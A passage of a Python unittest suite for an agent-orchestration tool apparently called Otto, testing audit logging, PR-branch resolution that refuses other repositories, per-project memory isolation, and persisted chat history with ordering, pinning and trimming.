        it itself — must not have that mention mistaken for its own PR (otherwise a follow-up's
        resume is sent onto a totally unrelated chat's branch, ci#issue observed 2026-08-24)."""
        import engine
        entries = [
            {"workflow": "web-1",
             "result": "blocked on #451, whose PR https://github.com/o/r/pull/452 is still open. "
                       "I stopped short of implementing and need input before proceeding."},
        ]
        orig = engine.iter_content_entries
        engine.iter_content_entries = lambda: iter(entries)
        try:
            self.assertIsNone(engine.pr_url_from_run("web-1"))
        finally:
            engine.iter_content_entries = orig

    def test_origin_slug_parses_https_and_ssh(self):
        import workspace
        self.assertEqual(workspace._origin_slug("https://github.com/acme-corp/ci.git"),
                         "acme-corp/ci")
        self.assertEqual(workspace._origin_slug("git@github.com:acme-corp/ci.git"),
                         "acme-corp/ci")
        self.assertIsNone(workspace._origin_slug(""))

    def test_pr_branch_refuses_other_repo(self):
        # A PR URL whose owner/name doesn't match the resolved repo's origin must be REFUSED —
        # never resolve (and later push a fix to) a PR in a different repo.
        import workspace
        orig_resolve, orig_run = workspace.resolve, workspace._run
        workspace.resolve = lambda repo: {"name": "ci", "path": "/x",
                                          "origin": "https://github.com/acme-corp/ci.git"}
        workspace._run = lambda *a, **k: (0, "some-branch", "")   # gh would answer, but must not be reached
        try:
            self.assertIsNone(workspace.pr_branch(
                "ci", "https://github.com/acme-corp/infra/pull/5"))
            self.assertIsNone(workspace.pr_branch("ci", "not a url"))
            self.assertEqual(workspace.pr_branch(
                "ci", "https://github.com/acme-corp/ci/pull/39"), "some-branch")
        finally:
            workspace.resolve, workspace._run = orig_resolve, orig_run


class AuditTests(unittest.TestCase):
    """The audit log must retain the full output so scheduled/unattended runs (which have
    no chat view) stay inspectable from the Audit tab (issue #22)."""

    def _cap(self):
        c = registry.Capability("skill", "deploy-status", "desc")
        c.risk = "read"
        return c

    def _isolate(self):
        import os, tempfile
        d = tempfile.mkdtemp(prefix="otto-audit-")
        orig = engine._DB
        engine._DB = os.path.join(d, "otto.db")
        return orig

    def _restore(self, orig):
        engine._DB = orig

    def test_a_per_run_lookup_reads_only_that_runs_rows(self):
        # Issue #57: every per-run reader scanned the whole trail and json.loads-ed each row,
        # several of them on the board's 15s poll, while `idx_audit_workflow` sat unused.
        cap = self._cap()
        orig = self._isolate()
        try:
            engine._audit("wf-a", "ask a", cap, "res a", 0.0, attempt=1)
            engine._audit("wf-b", "ask b", cap, "res b", 0.0, attempt=1)
            engine._audit("wf-a", "ask a", cap, "res a2", 0.0, attempt=2)
            self.assertEqual([e["workflow"] for e in engine.audit_entries_for("wf-a")],
                             ["wf-a", "wf-a"])
            self.assertEqual([e.get("result") for e in engine.content_entries_for("wf-a")],
                             ["res a", "res a2"])           # oldest first, as the scan yielded
            self.assertEqual(engine.audit_entries_for("wf-ghost"), [])
            self.assertEqual(engine.content_entries_for(None), [])
        finally:
            self._restore(orig)

    def test_a_needs_human_row_is_findable_without_decoding_the_trail(self):
        # The reaper's "already surfaced" set ran on every schedule fire and decoded the whole
        # audit table to answer it. The flag is a column now — and the backfill matters, or the
        # first sweep after the upgrade re-files runs a human has already seen.
        import sqlite3
        cap = self._cap()
        orig = self._isolate()
        try:
            engine._audit("wf-ok", "fine", cap, "done", 0.0, attempt=1)
            engine.record_terminal("wf-stuck", "stuck", cap, reason="verify_exhausted")
            self.assertEqual(engine.needs_human_wids(), {"wf-stuck"})

            # Simulate an install that predates the column: drop it and re-open.
            conn = sqlite3.connect(engine._DB)
            conn.execute("DROP INDEX IF EXISTS idx_audit_needs_human")
            conn.execute("ALTER TABLE audit DROP COLUMN needs_human")
            conn.commit()
            conn.close()
            self.assertEqual(engine.needs_human_wids(), {"wf-stuck"},
                             "the column was not backfilled from the rows already in the trail")
        finally:
            self._restore(orig)

    def test_needs_human_reasons_groups_every_reason_per_run(self):
        # The reaper tells its own `stuck_timeout` row from an unrelated one by reason (#387).
        cap = self._cap()
        orig = self._isolate()
        try:
            engine._audit("wf-ok", "fine", cap, "done", 0.0, attempt=1)
            engine.record_terminal("wf-s", "s", cap, reason="verify_exhausted")
            engine.record_terminal("wf-s", "s", cap, reason="stuck_timeout")
            self.assertEqual(audit.needs_human_reasons(),
                             {"wf-s": {"verify_exhausted", "stuck_timeout"}})
        finally:
            self._restore(orig)

    def test_content_split_keeps_audit_operational_and_content_full(self):
        # audit.log carries no chat-shaped content (request/result); that lives in the
        # separate content log, correlated back by workflow id.
        cap = self._cap()
        orig = self._isolate()
        try:
            engine._audit("wf-1", "req-short", cap, "ok", 0.0)                       # short
            engine._audit("wf-2", "req-long", cap, "x" * 1000, 0.0, attempt=2, verified=True)  # long
            audit_rows = list(engine.iter_audit_entries())
            content_rows = list(engine.iter_content_entries())
            for row in audit_rows:
                self.assertNotIn("request", row)
                self.assertNotIn("result", row)
                self.assertNotIn("result_preview", row)
            self.assertEqual(audit_rows[1]["attempt"], 2)
            self.assertIs(audit_rows[1]["verified"], True)
            self.assertEqual(content_rows[0]["workflow"], "wf-1")
            self.assertEqual(content_rows[0]["request"], "req-short")
            self.assertEqual(content_rows[0]["result"], "ok")
            self.assertEqual(content_rows[1]["request"], "req-long")
            self.assertEqual(content_rows[1]["result"], "x" * 1000)     # long: full output kept
        finally:
            self._restore(orig)

    def test_usage_normalizes_claude_json(self):
        # Maps the `claude -p` usage block; missing fields default to 0 (so a mock or an
        # error result with no usage never raises).
        u = engine._usage({"usage": {"input_tokens": 1200, "output_tokens": 800,
                                     "cache_read_input_tokens": 5000,
                                     "cache_creation_input_tokens": 300}})
        self.assertEqual(u, {"input": 1200, "output": 800, "cache_read": 5000, "cache_write": 300})
        self.assertEqual(engine._usage({}), {"input": 0, "output": 0, "cache_read": 0, "cache_write": 0})

    def test_tokens_and_model_recorded_when_present(self):
        cap = self._cap()
        orig = self._isolate()
        try:
            engine._audit("wf-1", "req", cap, "ok", 0.42, attempt=1,
                          tokens={"input": 10, "output": 20, "cache_read": 0, "cache_write": 0},
                          model="claude-opus-4-8")
            engine._audit("wf-2", "req", cap, "ok", 0.0)        # legacy call — no tokens/model
            rows = list(engine.iter_audit_entries())
            self.assertEqual(rows[0]["tokens"]["output"], 20)
            self.assertEqual(rows[0]["model"], "claude-opus-4-8")
            self.assertNotIn("tokens", rows[1])                 # absent, not null — keeps old logs clean
            self.assertNotIn("model", rows[1])
        finally:
            self._restore(orig)

    def test_duration_recorded_when_present(self):
        cap = self._cap()
        orig = self._isolate()
        try:
            engine._audit("wf-1", "req", cap, "ok", 0.0, duration_s=42.34)
            engine._audit("wf-2", "req", cap, "ok", 0.0)        # no duration
            rows = list(engine.iter_audit_entries())
            self.assertEqual(rows[0]["duration_s"], 42.3)       # rounded to 1 decimal
            self.assertNotIn("duration_s", rows[1])
        finally:
            self._restore(orig)


class ProjectIsolationTests(unittest.TestCase):
    """Per-project context isolation (issue #69): structured projects.json (back-compat),
    namespaced facts (read global+project, write project ns, never leak), per-project instructions."""

    def setUp(self):
        self._o_proj = registry.PROJECTS_FILE
        self._o_data = config.DATA_DIR
        self._o_db = engine._DB
        self._d = tempfile.mkdtemp(prefix="otto-proj-")
        config.DATA_DIR = self._d
        registry.PROJECTS_FILE = os.path.join(self._d, "projects.json")
        engine._DB = os.path.join(self._d, "otto.db")

    def tearDown(self):
        registry.PROJECTS_FILE = self._o_proj
        config.DATA_DIR = self._o_data
        engine._DB = self._o_db

    def _register(self, path, instructions=""):
        registry.save_projects([{"path": path, "instructions": instructions}])

    def test_old_string_list_migrates(self):
        with open(registry.PROJECTS_FILE, "w") as f:
            json.dump(["/repos/aws-cost-report", "/repos/infra"], f)   # OLD bare-string format
        self.assertEqual(registry.projects(), ["/repos/aws-cost-report", "/repos/infra"])
        self.assertEqual(registry.project_meta("/repos/infra")["instructions"], "")

    def test_namespace_slug(self):
        self.assertEqual(registry.project_namespace("/a/b/AWS Cost-Report/"), "aws-cost-report")

    def test_instructions_roundtrip_and_preserved_on_add(self):
        self._register("/repos/p1")
        registry.set_project_instructions("/repos/p1", "Tag team=sre.")
        self.assertEqual(registry.project_meta("/repos/p1")["instructions"], "Tag team=sre.")
        registry.add_project("/repos/p2")    # adding another project must not wipe p1's instructions
        self.assertEqual(registry.project_meta("/repos/p1")["instructions"], "Tag team=sre.")

    def test_facts_namespacing_and_isolation(self):
        proj = os.path.join(self._d, "aws-cost-report")
        engine._remember(registry.Capability("agent", "g", "d"), "r", ["global fact about vpc"])
        engine._remember(registry.Capability("agent", "p", "d"), "r", ["project fact about cost"], project=proj)
        self.assertEqual(engine.recent_facts(), ["global fact about vpc"])              # global run: only global
        self.assertEqual(engine.recent_facts(project=proj),
                         ["global fact about vpc", "project fact about cost"])           # project run: both
        self.assertEqual(len(engine.memory_events(engine._memory_ns(proj))), 1)         # written to its own namespace
        self.assertNotIn("project fact about cost", engine.recent_facts())              # never leaks to global

    def test_remember_dedupes_against_global_in_project(self):
        cap = registry.Capability("agent", "g", "d")
        proj = os.path.join(self._d, "p")
        engine._remember(cap, "r", ["shared fact"])                  # global
        engine._remember(cap, "r", ["shared fact"], project=proj)    # already visible globally -> dropped
        self.assertEqual(engine.memory_events(engine._memory_ns(proj)), [])   # nothing in the project ns

    def test_instructions_injected_only_in_project(self):
        proj = os.path.join(self._d, "p1")
        self._register(proj, "Always tag resources team=sre.")
        cap = registry.Capability("agent", "minion", "d")
        self.assertIn("team=sre", engine._memory_context("do x", cap, project=proj))
        self.assertNotIn("team=sre", engine._memory_context("do x", cap) or "")   # not in a non-project run

    def test_resolve_project(self):
        proj = os.path.join(self._d, "myrepo")
        self._register(proj)
        cap = registry.Capability("agent", "c", "d"); cap.cwd = proj
        self.assertEqual(engine._resolve_project(cap), proj)         # project cap -> via cwd
        cap2 = registry.Capability("agent", "c2", "d")               # global cap, no cwd
        self.assertIsNone(engine._resolve_project(cap2))
        orig = engine.workspace.resolve                              # repo-mode -> via workspace.resolve
        engine.workspace.resolve = lambda r: {"path": proj} if r == "myrepo" else None
        try:
            self.assertEqual(engine._resolve_project(cap2, repo="myrepo"), proj)
        finally:
            engine.workspace.resolve = orig


class ChatRunTalliesTests(unittest.TestCase):
    """A chat's footer counters are DERIVED from the runs it holds, never counted by a tab —
    a browser tally missed every run no tab watched finish (a daily job read 11 runs of 124)."""

    def setUp(self):
        self._orig = (chats._DB, engine._DB)
        self._tmp = tempfile.mkdtemp(prefix="otto-tallies-")
        chats._DB = engine._DB = os.path.join(self._tmp, "otto.db")
        list(engine.iter_audit_entries())                                 # create the audit tables

    def tearDown(self):
        chats._DB, engine._DB = self._orig
        shutil.rmtree(self._tmp, ignore_errors=True)

    def _row(self, wid, cost, outcome="ran", times=None, attempt=1):
        engine._append_audit({"at": "2026-12-16T10:00:00", "workflow": wid, "attempt": attempt,
                              "capability": "c", "outcome": outcome, "cost_usd": cost,
                              "times": times or {"RUN": {}}})

    def test_unwatched_runs_count_children_fold_in_and_neighbours_do_not(self):
        self._row("sched-a-1", 1.0)                                   # scheduled: no tab watched
        self._row("sched-a-2", 2.0)
        self._row("web-x", 0.5)
        self._row("web-x-d1", 0.1, outcome="plan_preview", times={})  # several rows per run
        self._row("web-x-d1", 0.15, times={"GATE": {}, "RUN": {}})    # gated delegate child
        self._row("web-x-r1", 4.0)                                    # a re-run: its own run
        self._row("web-xy", 9.0)                                      # shares a prefix, not ours
        for w in ("sched-a-1", "sched-a-2", "web-x", "web-x-r1"):
            chats.start_run("C", "req", run_id=w)
        self.assertEqual(chats.get("C")["stats"], {"runs": 4, "appr": 1, "cost": 7.75})

    def test_a_client_posted_tally_is_ignored(self):
        self._row("web-1", 0.3)
        chats.save({"id": "S", "title": "t", "run_id": "web-1", "messages": [],
                    "stats": {"runs": 99, "appr": 9, "cost": 9.0}})
        self.assertEqual(chats.get("S")["stats"], {"runs": 1, "appr": 0, "cost": 0.3})

    def test_a_declined_gate_is_not_an_approval(self):
        self._row("web-2", 0.1, outcome="plan_preview", times={"GATE": {}})
        chats.save({"id": "D", "title": "t", "run_id": "web-2", "messages": []})
        self.assertEqual(chats.get("D")["stats"], {"runs": 1, "appr": 0, "cost": 0.1})

    def test_deleting_a_chat_drops_its_links(self):
        self._row("web-3", 1.0)
        chats.save({"id": "G", "title": "t", "run_id": "web-3", "messages": []})
        chats.delete("G")
        chats.save({"id": "G", "title": "t", "messages": []})
        self.assertEqual(chats.get("G")["stats"]["runs"], 0)

    def test_history_is_backfilled_by_request_and_time(self):
        """Chats predating the link table: each turn claims the first later run asking it."""
        import storage
        chats.save({"id": "H", "title": "t", "messages": [
            {"role": "user", "text": "daily brief", "ts": "2026-12-16T09:00:00"},
            {"role": "user", "text": "daily brief", "ts": "2026-12-16T11:00:00"}]})
        for wid, at in (("sched-b-1", "2026-12-16T09:05:00"), ("sched-b-2", "2026-12-16T11:05:00"),
                        ("sched-b-0", "2026-12-15T09:05:00")):           # before the turn: not it
            engine._append_content(wid, at, request="daily brief")
            self._row(wid, 1.0)
        conn = storage.sqlite_connect(chats._DB)
        conn.execute("DROP TABLE chat_runs"); conn.commit(); conn.close()
        with mock.patch.object(chats, "_backfill_runs", side_effect=RuntimeError("boom")):
            with self.assertRaises(RuntimeError):
                chats.get("H")
        self.assertEqual(chats.get("H")["stats"]["runs"], 2, "a failed backfill reruns next time")


class ChatHistoryTests(unittest.TestCase):
    """Persisted chat history (issue #18)."""

    def setUp(self):
        self._orig = chats._DB
        self._tmp = tempfile.mkdtemp(prefix="otto-chats-")
        chats._DB = os.path.join(self._tmp, "otto.db")

    def tearDown(self):
        chats._DB = self._orig
        shutil.rmtree(self._tmp, ignore_errors=True)

    def test_save_get_list_delete(self):
        cid = chats.save({"id": "a", "title": "first", "session_id": "s1",
                          "cap": {"name": "demo-read"}, "messages": [{"role": "user", "text": "hi"}]})
        self.assertEqual(cid, "a")
        got = chats.get("a")
        self.assertEqual(got["title"], "first")
        self.assertEqual(got["session_id"], "s1")
        self.assertIn("created", got)
        self.assertIn("updated", got)
        summ = chats.list_summaries()[0]
        self.assertEqual(summ["messages"], 1)             # count, not bodies
        self.assertEqual(summ["cap"], "demo-read")
        self.assertNotIn("session_id", summ)              # summary stays lightweight
        chats.delete("a")
        self.assertIsNone(chats.get("a"))

    def _three(self):
        for cid in ("a", "b", "c"):
            chats.save({"id": cid, "title": cid, "messages": [{"role": "user", "text": "hi"}]})
        return [c["id"] for c in chats.list_summaries()]

    def test_a_dragged_order_replaces_newest_first_and_survives_a_save(self):
        self.assertEqual(self._three(), ["c", "b", "a"])
        self.assertEqual(chats.set_order(["a", "c", "b", "ghost", "a"]), ["a", "c", "b"])
        self.assertEqual([c["id"] for c in chats.list_summaries()], ["a", "c", "b"])
        # _upsert_row is INSERT OR REPLACE: an order kept as a column would be wiped right here.
        chats.save({"id": "b", "title": "b2", "messages": [{"role": "user", "text": "again"}]})
        self.assertEqual([c["id"] for c in chats.list_summaries()], ["a", "c", "b"])

    def test_a_chat_the_order_does_not_name_comes_first_and_pinned_still_floats(self):
        self._three()
        chats.set_order(["a", "b", "c"])
        chats.save({"id": "new", "title": "new", "messages": [{"role": "user", "text": "hi"}]})
        self.assertEqual([c["id"] for c in chats.list_summaries()], ["new", "a", "b", "c"])
        chats.set_pinned("c", True)
        rows = chats.list_summaries()
        self.assertEqual([c["id"] for c in rows], ["c", "new", "a", "b"])
        self.assertEqual([c["manual"] for c in rows], [True, False, True, True])

    def test_an_empty_order_returns_the_list_to_newest_first(self):
        newest_first = self._three()
        chats.set_order(["a", "b", "c"])
        self.assertEqual(chats.set_order([]), [])
        rows = chats.list_summaries()
        self.assertEqual([c["id"] for c in rows], newest_first)
        self.assertFalse(any(c["manual"] for c in rows))

    def test_a_recreated_chat_does_not_inherit_a_deleted_ones_position(self):
        # Ingress chat ids are deterministic (gh-pr-..., a Slack key), so an id comes back.
        for drop in (lambda: chats.delete("a"), chats.delete_unpinned):
            self._three()
            chats.set_order(["c", "b", "a"])
            drop()
            chats.save({"id": "a", "title": "a", "messages": [{"role": "user", "text": "hi"}]})
            row = next(c for c in chats.list_summaries() if c["id"] == "a")
            self.assertFalse(row["manual"])

    def test_a_trimmed_chat_leaves_no_order_row(self):
        self._three()
        chats.set_order(["c", "b", "a"])
        with mock.patch.object(chats, "MAX_CHATS", 2):
            chats.save({"id": "d", "title": "d", "messages": [{"role": "user", "text": "hi"}]})
        with chats._conn() as conn:
            left = {r["chat_id"] for r in conn.execute("SELECT chat_id FROM chat_order")}
        self.assertEqual(left, {c["id"] for c in chats.list_summaries()} - {"d"})

    def _ids(self):
        return [c["id"] for c in chats.list_summaries()]

    def _run(self, cid, wid):
        chats.save({"id": cid, "title": cid, "run_id": wid,
                    "messages": [{"role": "user", "text": "hi"}]})

    def test_a_running_chat_floats_above_the_dragged_order_then_drops_back(self):
        self._three()
        chats.set_order(["a", "b", "c"])
        self._run("c", "web-1")
        self.assertEqual(self._ids(), ["c", "a", "b"])
        self.assertTrue(chats.list_summaries()[0]["floated"])
        self._run("c", "")
        self.assertEqual(self._ids(), ["a", "b", "c"])

    def test_newest_first_is_untouched_by_a_running_chat(self):
        # No manual order, nothing to rescue: the float exists for a chat the order buried.
        self._three()
        self._run("a", "web-1")
        chats.save({"id": "b", "title": "b", "messages": [{"role": "user", "text": "more"}]})
        self.assertEqual(self._ids(), ["b", "a", "c"])
        self.assertFalse(any(c["floated"] for c in chats.list_summaries()))

    def test_the_order_is_stored_as_given_even_while_a_chat_runs(self):
        # The client sends POSITIONS; a server that re-guessed them from "who is running now"
        # misplaced a chat whose run started or ended during the drag.
        self._three()
        chats.set_order(["a", "b", "c"])
        self._run("c", "web-1")
        self.assertEqual(chats.set_order(["b", "a", "c"]), ["b", "a", "c"])
        self.assertEqual(self._ids(), ["c", "b", "a"])
        self.assertEqual([c["pos"] for c in chats.list_summaries()], [2, 0, 1])

    def test_reordering_changes_no_chat(self):
        # Display only: every chat reads back identical, `updated` included (the trim's key).
        self._three()
        before = {c: chats.get(c) for c in ("a", "b", "c")}
        chats.set_order(["a", "b", "c"])
        self.assertEqual({c: chats.get(c) for c in ("a", "b", "c")}, before)

    def test_a_workflow_opened_repo_mode_chat_records_its_git_identity(self):
        # The turn a WORKFLOW records (chat_key — a needs-you retry, any unattended run) has no
        # browser to persist repo/git_run_id client-side. Without them the chat is not continuable
        # at all: /api/continue sends nothing, OttoWorkflow skips _resume_workspace, and the
        # follow-up `claude -p --resume`s from Otto's own directory instead of the clone's path —
        # no session there, so the reply is `(no output)`. Measured on web-7e400cb0 (2026-08-05):
        # two follow-ups, 0 tokens each, stderr "No conversation found with session ID".
        chats.start_run("web-7e400cb0", "work on issue #359", labels=["retry"],
                        cap={"name": "sre-minion"}, run_id="web-7e400cb0")
        chats.finish_run("web-7e400cb0", "opened PR #364", session_id="sess-1",
                         cap={"name": "sre-minion"}, repo="infra", git_run_id="web-7e400cb0")
        got = chats.get("web-7e400cb0")
        self.assertEqual(got["repo"], "infra")
        self.assertEqual(got["git_run_id"], "web-7e400cb0")

    def test_git_identity_is_recoverable_from_the_session_alone(self):
        # The server-side backstop: a client that sends no repo (a stale tab, an old client) must
        # not silently lose resumability — the store can answer from the session id alone.
        chats.finish_run("c", "done", session_id="sess-1", cap={"name": "sre-minion"},
                         repo="infra", git_run_id="web-7e400cb0")
        self.assertEqual(chats.git_identity("sess-1"),
                         {"repo": "infra", "git_run_id": "web-7e400cb0"})

    def test_git_identity_is_empty_when_it_cannot_be_pinned_unambiguously(self):
        self.assertEqual(chats.git_identity(None), {})
        self.assertEqual(chats.git_identity("nope"), {})
        # A non-repo chat has no identity to hand back (and must not yield repo=None as if it did).
        chats.finish_run("plain", "hi", session_id="sess-2", cap={"name": "assistant"})
        self.assertEqual(chats.git_identity("sess-2"), {})
        # Two chats claiming one session: we cannot tell which clone to rebuild, so refuse rather
        # than point a follow-up at another task's workspace.
        chats.finish_run("a", "x", session_id="dup", cap={"name": "m"}, repo="infra",
                         git_run_id="web-1")
        chats.finish_run("b", "y", session_id="dup", cap={"name": "m"}, repo="ci",
                         git_run_id="web-2")
        self.assertEqual(chats.git_identity("dup"), {})

    def test_a_later_non_repo_turn_does_not_clobber_the_git_identity(self):
        # save() merges these via kept(), and finish_run must not defeat that: a follow-up turn in
        # the same thread that isn't repo-mode (or a direct-path resume, which sends neither) would
        # otherwise erase the identity the first turn established and break every turn after it.
        chats.finish_run("c", "first", session_id="s1", cap={"name": "sre-minion"},
                         repo="infra", git_run_id="web-7e400cb0")
        chats.finish_run("c", "second", session_id="s2", cap={"name": "sre-minion"})
        got = chats.get("c")
        self.assertEqual(got["repo"], "infra")
        self.assertEqual(got["git_run_id"], "web-7e400cb0")
        self.assertEqual(got["session_id"], "s2")     # the turn's own fields still advance

    def test_upsert_preserves_created(self):
        chats.save({"id": "x", "title": "t", "messages": []})
        created = chats.get("x")["created"]
        chats.save({"id": "x", "title": "t2", "messages": [{"role": "user", "text": "y"}]})
        self.assertEqual(chats.get("x")["created"], created)   # created preserved on update
        self.assertEqual(chats.get("x")["title"], "t2")        # new fields applied
        self.assertEqual(len(chats.list_summaries()), 1)       # upsert, not append

    def test_save_without_id_is_noop(self):
        self.assertIsNone(chats.save({"title": "no id"}))
        self.assertEqual(chats.list_summaries(), [])

    def test_capped_to_max(self):
        for i in range(chats.MAX_CHATS + 12):
            chats.save({"id": f"c{i}", "title": str(i), "messages": []})
        self.assertLessEqual(len(chats.list_summaries()), chats.MAX_CHATS)

    def test_a_pinned_chat_survives_a_trim(self):
        """The trim ranked by recency alone while the sidebar ranks pins first, so a pinned
        thread left idle for a few weeks fell past MAX_CHATS and lost its row and every one of
        its messages on the next unrelated save. Measured on a live store sitting at 98/100
        with two pins. A pin is the user saying "do not lose this", so it is exempt from the
        cap and spends no slot: MAX_CHATS counts UNPINNED chats."""
        chats.save({"id": "keep", "title": "pinned and stale",
                    "messages": [{"role": "user", "text": "do not lose me"}]})
        chats.set_pinned("keep", True)
        for i in range(chats.MAX_CHATS + 12):
            chats.save({"id": f"c{i}", "title": str(i), "messages": []})
        kept = chats.get("keep")
        self.assertIsNotNone(kept, "the trim deleted a pinned chat")
        self.assertEqual([m["text"] for m in kept["messages"]], ["do not lose me"])
        # The cap still bites — it just counts only the rows the trim is allowed to touch.
        self.assertEqual(len([c for c in chats.list_summaries() if not c["pinned"]]),
                         chats.MAX_CHATS)

    def test_job_and_event_threads_never_evict_a_persons_chat(self):
        """A job opens a thread per firing, so a shared cap let a 15-minute cron delete every
        unpinned conversation in about a day. They are trimmed in their own pool."""
        chats.save({"id": "mine", "title": "a person's chat", "messages": []})
        chats.save({"id": "back", "title": "retried", "labels": ["retry"], "messages": []})
        chats.save({"id": "weekly", "title": "weekly report", "labels": ["scheduled-job"],
                    "messages": []})
        for i in range(chats.MAX_RUN_CHATS + 12):
            chats.save({"id": f"j{i}", "title": "every 15m", "labels": ["scheduled-job"], "messages": []})
            chats.save({"id": f"t{i}", "title": f"alert {i}", "labels": ["slack-trigger"], "messages": []})
        for cid in ("mine", "back", "weekly"):        # nor does one busy job evict another job
            self.assertIsNotNone(chats.get(cid), cid)
        busy = [c for c in chats.list_summaries() if c["title"] == "every 15m"]
        trig = [c for c in chats.list_summaries() if "slack-trigger" in c["labels"]]
        self.assertEqual((len(busy), len(trig)), (chats.MAX_RUN_CHATS, chats.MAX_RUN_CHATS))

    def test_labels_persist_across_upsert(self):
        chats.save({"id": "L", "title": "t", "labels": ["scheduled-job"], "messages": []})
        self.assertEqual(chats.get("L")["labels"], ["scheduled-job"])
        self.assertEqual(chats.list_summaries()[0]["labels"], ["scheduled-job"])
        # An upsert that omits labels keeps the existing ones (None = leave as-is).
        chats.save({"id": "L", "title": "t2", "messages": []})
        self.assertEqual(chats.get("L")["labels"], ["scheduled-job"])

    def test_pin_persists_sorts_and_preserves_content(self):
        chats.save({"id": "p1", "title": "old", "messages": []})
        chats.save({"id": "p2", "title": "new", "messages": [{"role": "user", "text": "hi"}]})
        # set_pinned flips the flag without clobbering title/messages (unlike save).
        self.assertTrue(chats.set_pinned("p1", True))
        self.assertTrue(chats.get("p1")["pinned"])
        self.assertEqual(chats.get("p1")["title"], "old")
        # pinned chat floats to the top even though it's older.
        summ = chats.list_summaries()
        self.assertEqual(summ[0]["id"], "p1")
        self.assertTrue(summ[0]["pinned"])
        # an upsert that omits pinned keeps it; unpin clears it.
        chats.save({"id": "p1", "title": "old2", "messages": []})
        self.assertTrue(chats.get("p1")["pinned"])
        self.assertFalse(chats.set_pinned("p1", False))
        self.assertFalse(chats.get("p1")["pinned"])
        self.assertIsNone(chats.set_pinned("missing", True))   # unknown id

    def test_run_id_persists_and_clears(self):
        # A live web run stamps run_id so a reload / chat switch can reattach to the workflow.
        chats.save({"id": "R", "title": "t", "run_id": "web-abc123", "messages": []})
        self.assertEqual(chats.get("R")["run_id"], "web-abc123")
        self.assertEqual(chats.list_summaries()[0]["run_id"], "web-abc123")
        # When the turn finishes the UI clears it (run_id=None) so it's no longer reattached.
        chats.save({"id": "R", "title": "t", "run_id": None, "messages": []})
        self.assertIsNone(chats.get("R")["run_id"])
        self.assertIsNone(chats.list_summaries()[0]["run_id"])

    def test_append_run_creates_then_appends(self):
        # First firing of a scheduled job creates the chat (request + result as two turns).
        chats.append_run("chat-sched1", "check builds", "all green",
                         title="check builds", session_id="s1",
                         cap={"name": "ci-cli"}, labels=["scheduled-job"])
        c = chats.get("chat-sched1")
        self.assertEqual([m["role"] for m in c["messages"]], ["user", "otto"])
        self.assertEqual(c["messages"][1]["text"], "all green")
        self.assertEqual(c["labels"], ["scheduled-job"])
        self.assertEqual(c["title"], "check builds")
        # Second firing appends to the SAME chat and keeps the original title.
        chats.append_run("chat-sched1", "check builds", "one red build",
                         title="check builds", labels=["scheduled-job"])
        c = chats.get("chat-sched1")
        self.assertEqual(len(c["messages"]), 4)            # appended, not replaced
        self.assertEqual(c["messages"][-1]["text"], "one red build")
        self.assertEqual(len(chats.list_summaries()), 1)   # one chat, not two

    def test_start_run_then_finish_run(self):
        # start_run opens the thread mid-flight: request + a PENDING placeholder, visible in
        # the sidebar before any result exists.
        chats.start_run("gh-issue-9", "do the thing", title="do the thing",
                        labels=["github-ticket"])
        c = chats.get("gh-issue-9")
        self.assertEqual([m["role"] for m in c["messages"]], ["user", "otto"])
        self.assertTrue(c["messages"][1].get("pending"))   # placeholder, not a real reply yet
        self.assertEqual(c["labels"], ["github-ticket"])
        self.assertIsNone(c["session_id"])                 # no session until it finishes
        # finish_run REPLACES the placeholder in place (not appended) and records session/cap.
        chats.finish_run("gh-issue-9", "all done", session_id="s7", cap={"name": "x"})
        c = chats.get("gh-issue-9")
        self.assertEqual(len(c["messages"]), 2)            # placeholder filled, not appended
        self.assertEqual(c["messages"][1]["text"], "all done")
        self.assertFalse(c["messages"][1].get("pending"))
        self.assertEqual(c["session_id"], "s7")
        self.assertEqual(c["title"], "do the thing")       # title preserved

    def test_a_concurrent_browser_turn_is_not_lost_by_an_appending_writer(self):
        """Issue #40: the run-recording writers used to get() the message list on one
        connection and save() it back on another, deleting and rewriting every row. server.py
        and worker.py write the same chat id on a reattached thread, so a turn landing in that
        gap was erased. append_messages() does the row merge and the INSERT in ONE storage.tx,
        so both writers' turns survive."""
        chats.append_run("race", "seed", "seeded")
        errors, n = [], 40

        def browser():
            for i in range(n):
                try:
                    chats.append_run("race", f"browser {i}", "ok")
                except Exception as e:                    # noqa: BLE001 - the bug under test
                    errors.append(repr(e))

        def worker():
            for i in range(n):
                try:
                    chats.start_run("race", f"worker {i}")
                    chats.finish_run("race", "done")
                except Exception as e:                    # noqa: BLE001
                    errors.append(repr(e))

        a, b = threading.Thread(target=browser), threading.Thread(target=worker)
        a.start(); b.start(); a.join(); b.join()
        self.assertEqual([], errors)
        texts = [m["text"] for m in chats.get("race")["messages"]]
        missing = [f"{who} {i}" for who in ("browser", "worker") for i in range(n)
                   if f"{who} {i}" not in texts]
        self.assertEqual([], missing, f"{len(missing)}/{2 * n} turns were lost")
        self.assertFalse([m for m in chats.get("race")["messages"] if m.get("pending")],
                         "a placeholder survived its own finish_run")

    def test_appending_writers_keep_the_threads_identity(self):
        # The row merge moved inside the transaction must still preserve what the old
        # read-then-save did: title, session_id and cap survive a turn that supplies neither.
        chats.start_run("keep-1", "first", title="first", cap={"name": "sre"})
        chats.finish_run("keep-1", "done", session_id="s-keep", cap={"name": "sre"},
                         repo="infra", git_run_id="web-1")
        chats.start_run("keep-1", "second", title="ignored")
        c = chats.get("keep-1")
        self.assertEqual(c["title"], "first")              # a later turn never re-titles
        self.assertEqual(c["session_id"], "s-keep")        # start_run keeps the binding
        self.assertEqual(c["cap"], {"name": "sre"})
        self.assertEqual((c["repo"], c["git_run_id"]), ("infra", "web-1"))

    def test_message_cap_applies_to_appended_turns(self):
        # The wholesale path trimmed to MAX_MESSAGES by slicing the list it was handed; the
        # appending path has no list, so it trims the table instead.
        for i in range(chats.MAX_MESSAGES // 2 + 5):
            chats.append_run("capped", f"q{i}", f"a{i}")
        msgs = chats.get("capped")["messages"]
        self.assertEqual(len(msgs), chats.MAX_MESSAGES)
        self.assertEqual(msgs[-1]["text"], f"a{chats.MAX_MESSAGES // 2 + 4}")   # newest kept

    def test_finish_run_without_start_falls_back_to_append(self):
        # If start_run was skipped, finish_run still records the result rather than dropping it.
        chats.finish_run("orphan-1", "result only", session_id="s8")
        c = chats.get("orphan-1")
        self.assertEqual(c["messages"][-1]["text"], "result only")
        self.assertEqual(c["session_id"], "s8")

    def test_find_reattach_matches_unresolved_chat(self):
        # A board-retry reattaches to the interactive chat still awaiting a good result.
        chats.save({"id": "c1", "title": "add tyler", "messages": [
            {"role": "user", "text": "Add tyler to CODEOWNERS"},
            {"role": "otto", "text": "⚠️ **Needs human review** — this did not pass verify."}]})
